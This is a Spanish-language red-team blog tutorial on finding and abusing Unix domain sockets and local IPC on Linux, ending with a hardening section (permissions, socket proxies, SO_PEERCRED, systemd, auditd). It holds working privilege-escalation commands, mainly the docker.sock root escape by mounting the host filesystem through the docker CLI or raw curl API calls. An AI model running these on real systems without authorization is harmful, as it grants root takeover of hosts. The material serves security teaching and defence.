---
title: "Abuso de Sockets Unix e IPC Local en Linux: Cuando No Hay Puertos Abiertos"
categories: [Ciberseguridad, Red Team]
tags: [Linux, Red Team, IPC, Sockets, Docker, Escalada]
date: 2027-01-01
published: true
page_id: 38
---

{% assign _026_enum_ofensiva = site.posts | where: "page_id", 26 | first %}
{% assign _028_escalada_priv = site.posts | where: "page_id", 28 | first %}
{% assign _036_nmap_avanzado = site.posts | where: "page_id", 36 | first %}

Después de escanear la red externa con técnicas como las de <a href="{{ _036_nmap_avanzado.url }}" target="_blank" rel="noopener noreferrer">Nmap Avanzado</a> y conseguir acceso a una máquina Linux, es muy común encontrarse con un panorama aparentemente limpio: `ss -tulnp` no muestra servicios internos interesantes, no hay binarios SUID obvios y `sudo -l` está vacío.

Sin embargo, muchos *daemons* modernos no se comunican por TCP/UDP, sino mediante **Unix Domain Sockets (UDS)** e **IPC local** (comunicación entre procesos). Un archivo `.sock` con permisos demasiado amplios —o un *abstract socket* sin validación de credenciales— puede permitir que un usuario local controle acciones de un servicio que se ejecuta con más privilegios.

> **Aviso de laboratorio:** Todas las pruebas y técnicas de este artículo deben ejecutarse únicamente en entornos propios, laboratorios controlados o sistemas con autorización explícita por escrito.

### 📋 Ficha Técnica

| Atributo | Detalle |
| :--- | :--- |
| **Entorno** | GNU/Linux (servidores, hosts de contenedores y entornos con microservicios) |
| **Herramientas** | `ss`, `find`, `curl --unix-socket`, `socat`, `python3`, `strace` |
| **Enfoque** | Enumeración de *sockets* Unix (`filesystem` y `abstract`), `SO_PEERCRED`, protocolos no-HTTP, `docker.sock`/`containerd.sock` y *hardening* |
| **Relación** | Complementa Enumeración Ofensiva, Escalada de Privilegios y Nmap Avanzado |

## Índice

* [1. Qué es un Socket Unix y por qué suele pasarse por alto](#que-es-uds)
* [2. Enumeración rápida: *filesystem sockets* y *abstract sockets*](#enumeracion-sockets)
* [3. Interactuar con *sockets* HTTP, texto plano y protocolos binarios](#interaccion-cli)
* [4. Caso de alto impacto: abuso de `docker.sock` (y otros *runtimes*)](#docker-sock)
* [5. Otros *sockets* frecuentes en auditorías reales (`mysql`, `redis`, `php-fpm`, `dbus`)](#otros-sockets)
* [6. Detección y *hardening* verificable de IPC local](#deteccion-hardening)
* [7. Tabla de verificación rápida y cierre](#resumen-ipc)

<br>

---

<div id="que-es-uds"></div>

## 1. Qué es un Socket Unix y por qué suele pasarse por alto

Un **Unix Domain Socket (`AF_UNIX`)** funciona como un canal bidireccional entre procesos dentro del mismo host. A diferencia de un *socket* TCP:

* **No usa IP ni puerto:** en el caso de los *filesystem sockets*, se representa como un archivo especial (tipo `s`) en el sistema de archivos (por ejemplo, `/run/docker.sock` o `/tmp/app.sock`). Los *abstract sockets* existen sin esa entrada en disco.
* **No atraviesa la pila de red TCP/IP:** evita firewalls de red (`iptables`/`nftables`) y no aparece en ningún barrido de Nmap.
* **Su control de acceso por defecto es el sistema de archivos:** quien tenga permisos de lectura y escritura (`rw`) sobre el archivo `.sock` (por usuario, grupo o ACL) suele poder enviar comandos al servicio que escucha detrás.

### El papel de `SO_PEERCRED` (y por qué importa)

A nivel de *kernel*, los *sockets* Unix permiten que el servicio servidor consulte la identidad real del proceso cliente (`pid`, `uid` y `gid`) mediante la opción **`SO_PEERCRED`**. Esto permite autenticación fuerte sin contraseñas. El problema ocurre cuando un servicio omite esa verificación y **confía ciegamente en los permisos del archivo `.sock`**: si cualquiera puede escribir en él, cualquiera puede ordenarle acciones al *daemon* (que suele correr como `root`).

<br>

---

<div id="enumeracion-sockets"></div>

## 2. Enumeración rápida: *filesystem sockets* y *abstract sockets*

Como complemento a la enumeración base que cubrimos en <a href="{{ _026_enum_ofensiva.url }}" target="_blank" rel="noopener noreferrer">Enumeración Ofensiva y Reconocimiento de Bajo Ruido</a>, conviene revisar tanto los *sockets* visibles en disco como los **abstract sockets**.

```bash
# Listar todos los sockets Unix en escucha con su proceso propietario (si hay permisos)
❯ ss -xlpn

# Buscar archivos de tipo socket escribibles por el usuario actual en rutas comunes
❯ find /run /var/run /tmp /opt /srv /var/lib -type s -writable 2>/dev/null

# Verificar permisos exactos, grupo propietario y ACLs de un socket sospechoso
❯ ls -la /var/run/docker.sock
❯ getfacl /var/run/docker.sock 2>/dev/null
```

### No olvides los *Abstract Sockets* (`\0nombre` / `@nombre`)

Linux soporta un tipo especial de *socket* Unix llamado **abstract namespace socket**: no existe como archivo en disco (por lo tanto **`find -type s` nunca lo encontrará**). En la salida de `ss -xlpn` o `/proc/net/unix` aparecen prefijados con `@`:

```bash
# Ver sockets Unix abstractos desde /proc/net/unix
❯ awk '$8 ~ /^@/ {print $8}' /proc/net/unix
```

Como no tienen un archivo asociado, **no heredan permisos del sistema de archivos (`chmod`/`chown`)**. Su visibilidad depende del *network namespace* y de la política aplicada por el servicio; por ello, una aplicación que exponga acciones sensibles debe validar al cliente en código (por ejemplo con `SO_PEERCRED`) o aplicar otro mecanismo de autorización.

### Qué priorizar en la revisión

* Sockets con permisos `666` (`srw-rw-rw-`) accesibles para cualquier usuario local.
* Sockets pertenecientes a un grupo en el que tu usuario sea miembro (`docker`, `lxd`, `incus`, `www-data` o grupos de aplicación).
* Sockets creados en `/tmp`, `/dev/shm` o carpetas de *deploy* por *scripts* internos o *daemons* propios.

<br>

---

<div id="interaccion-cli"></div>

## 3. Interactuar con *sockets* HTTP, texto plano y protocolos binarios

Muchos servicios locales hablan **HTTP/REST** o **JSON** sobre el *socket* Unix, mientras que otros emplean texto plano o *framing* binario propio.

### Si el servicio habla HTTP (`curl --unix-socket`)

```bash
# Consultar un endpoint local exponiendo solo el archivo .sock
❯ curl --unix-socket /run/app.sock http://localhost/status

# Consultar la versión del daemon de Docker vía API local
❯ curl --unix-socket /var/run/docker.sock http://localhost/version
```

### Si el servicio habla texto plano o protocolo propio (`socat`)

```bash
# Conectarse de forma interactiva a un socket Unix en disco
❯ socat - UNIX-CONNECT:/tmp/internal.sock

# Conectarse a un abstract socket (@nombre)
❯ socat - ABSTRACT-CONNECT:mi_servicio_ipc

# Enviar un comando puntual y leer la respuesta
❯ echo "PING" | socat - UNIX-CONNECT:/tmp/internal.sock
```

### Alternativa nativa y protocolos con *framing* (`python3`)

Si `socat` no está instalado en el sistema (muy frecuente en servidores endurecidos), el módulo estándar `socket` de Python resuelve tanto *sockets* en disco como *abstractos* (`\x00nombre`) y permite enviar bytes crudos:

```python
import socket

# Conexión a un socket en disco (para un abstract socket usa "\x00mi_servicio_ipc")
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/tmp/internal.sock")

# Enviar mensaje de texto o trama binaria
s.sendall(b"STATUS\n")
print(s.recv(4096).decode(errors="ignore"))
s.close()
```

### Cómo descubrir el formato si no hay documentación

Si un cliente legítimo ya se comunica con ese *socket* y tienes permisos sobre el proceso, puedes observar los mensajes exactos (`connect`, `sendto`/`write`, `recvfrom`/`read`) con **`strace`**:

```bash
❯ strace -f -s 256 -e trace=network,read,write <cliente_legitimo>
```

<br>

---

<div id="docker-sock"></div>

## 4. Caso de alto impacto: abuso de `docker.sock` (y otros *runtimes*)

El ejemplo más contundente de abuso de IPC local (directamente ligado a lo visto en <a href="{{ _028_escalada_priv.url }}" target="_blank" rel="noopener noreferrer">Escalada de Privilegios en Linux</a>) ocurre cuando un usuario sin privilegios —o un contenedor comprometido— tiene acceso de escritura a **`/var/run/docker.sock`**.

Tener acceso a la API del *daemon* de Docker equivale a tener control **`root`** sobre el host, porque permite crear un contenedor montando el sistema de archivos raíz (`/`) del servidor dentro del contenedor:

### Con el binario `docker` instalado

```bash
❯ docker run --rm -it -v /:/mnt/host alpine chroot /mnt/host /bin/sh
```

### Sin el binario `docker` (usando solo `curl --unix-socket`)

Es muy común encontrar el *socket* montado dentro de un contenedor de CI/CD, *dashboard* o *runner* donde no existe el CLI de `docker`. Aun así, puedes hablar directamente con la API REST del *daemon*:

```bash
# 1. Listar imágenes ya disponibles localmente (evita descargar nada de internet)
❯ curl -s --unix-socket /var/run/docker.sock http://localhost/images/json | head -c 500

# 2. Crear un contenedor que monte / del host en /mnt/host (ajusta "Image" a una imagen local)
❯ curl -s --unix-socket /var/run/docker.sock -H "Content-Type: application/json" \
  -d '{
    "Image": "alpine",
    "Cmd": ["/bin/sh", "-c", "id > /mnt/host/tmp/poc_uds && ls -la /mnt/host/root"],
    "HostConfig": {"Binds": ["/:/mnt/host"]}
  }' \
  http://localhost/containers/create

# 3. Iniciar el contenedor usando el Id devuelto en el paso anterior
❯ curl -s --unix-socket /var/run/docker.sock -X POST \
  http://localhost/containers/<CONTAINER_ID>/start
```

### Variantes modernas: `containerd.sock`, `crio.sock` y `podman.sock`

En clústeres Kubernetes o hosts modernos donde Docker ya no es el *runtime* principal, conviene revisar también **`/run/containerd/containerd.sock`**, **`/run/crio/crio.sock`** y **`/run/podman/podman.sock`**. El impacto exacto depende del *runtime*, de su API y de la configuración del socket; el acceso no siempre equivale directamente al control total del nodo.

<br>

---

<div id="otros-sockets"></div>

## 5. Otros *sockets* frecuentes en auditorías reales

Más allá de los *runtimes* de contenedores, hay varios *sockets* Unix que vale la pena inspeccionar durante una revisión interna:

* **LXD / Incus (`unix.socket`):** permite crear un contenedor privilegiado montando el disco raíz del host (`/`) de forma prácticamente idéntica a Docker.
* **PHP-FPM / Gunicorn / uWSGI:** cuando se exponen con permisos demasiado laxos, permiten enviar peticiones directamente al *backend* saltándose reglas de autenticación, WAF o restricciones configuradas únicamente en Nginx o Apache.
* **MySQL / PostgreSQL / Redis locales:** muchos gestores escuchan primero en un *socket* Unix (`/var/run/mysqld/mysqld.sock`, `/run/postgresql/.s.PGSQL.5432`, `/var/run/redis/redis-server.sock`) con reglas de confianza (*peer authentication* / sin contraseña) distintas a las de TCP.
* **D-Bus y `systemd` *private sockets*:** canales IPC estándar de escritorio y administración del sistema donde políticas mal definidas pueden permitir reiniciar unidades, leer propiedades sensibles o invocar métodos privilegiados.
* ***Daemons* internos de administración o despliegue:** servicios hechos a medida que reciben órdenes en texto plano o JSON esperando que *"solo procesos locales"* puedan conectarse.

<br>

---

<div id="deteccion-hardening"></div>

## 6. Detección y *hardening* verificable de IPC local

Desde la perspectiva defensiva, proteger los *sockets* Unix no requiere firewalls complejos, sino higiene estricta en permisos, código y aislamiento de `systemd`:

1. **Principio de mínimo privilegio en el archivo `.sock`:** restringir el directorio padre (`0750`) y el propio *socket* (`0660`) únicamente al usuario y grupo indispensables. Evitar siempre `0666` o rutas compartidas como `/tmp`.
2. **No montar `/var/run/docker.sock` en contenedores no confiables:** cuando un *runner* o herramienta de monitoreo necesite consultar Docker, usar un proxy de API de solo lectura (*socket proxy*) que bloquee endpoints críticos como `/containers/create` o `/exec`.
3. **Validación en el servidor con `SO_PEERCRED`:** en *daemons* propios (y especialmente en *abstract sockets*), verificar siempre el `uid`/`gid` del proceso remoto antes de ejecutar acciones privilegiadas:

```python
import socket, struct

# Leer credenciales del cliente conectado (pid, uid, gid) en Linux
creds = conn.getsockopt(socket.SOL_SOCKET, socket.SO_PEERCRED, struct.calcsize("3i"))
pid, uid, gid = struct.unpack("3i", creds)
```

4. **Aislamiento en unidades `systemd`:** usar directivas como `PrivateNetwork=yes` (que también aísla *abstract sockets*) y `RestrictAddressFamilies=AF_UNIX AF_INET` para reducir la superficie de exposición de cada servicio.
5. **Auditoría con `auditd`:** vigilar conexiones o escrituras sobre *sockets* críticos (como `docker.sock`) realizadas por usuarios ajenos al servicio legítimo:

```bash
# Vigilar accesos de escritura/conexión al socket de Docker en /etc/audit/rules.d/
-w /var/run/docker.sock -p wa -k docker_sock_access
```

<br>

---

<div id="resumen-ipc"></div>

## 7. Tabla de verificación rápida

| Paso | Comando / Acción | Objetivo |
| :--- | :--- | :--- |
| **1. Descubrir en disco** | `ss -xlpn` y `find /run /var/run /tmp -type s -writable 2>/dev/null` | Detectar *sockets* activos y accesibles para tu usuario. |
| **2. Descubrir abstractos** | `awk '$8 ~ /^@/ {print $8}' /proc/net/unix` | Detectar *abstract sockets* invisibles para `find`. |
| **3. Identificar permisos** | `ls -la <ruta.sock>` y `getfacl <ruta.sock>` | Verificar usuario, grupo y ACLs efectivas. |
| **4. Probar HTTP** | `curl --unix-socket <ruta.sock> http://localhost/` | Validar APIs locales sin autenticación (`docker.sock`, proxies). |
| **5. Probar raw / binario** | `socat - UNIX-CONNECT:<ruta.sock>` o `python3` | Interactuar con *daemons* de texto plano o protocolos propios. |
| **6. Reconstruir protocolo** | `strace -f -s 256 -e trace=network,read,write <bin>` | Observar tramas exactas enviadas por un cliente legítimo. |

## Cierre

Cuando un servidor Linux parece no tener puertos internos expuestos ni vectores obvios de escalada, mirar los **Unix Domain Sockets** suele revelar la verdadera superficie de ataque local: servicios que confían ciegamente en que el sistema de archivos los protege.
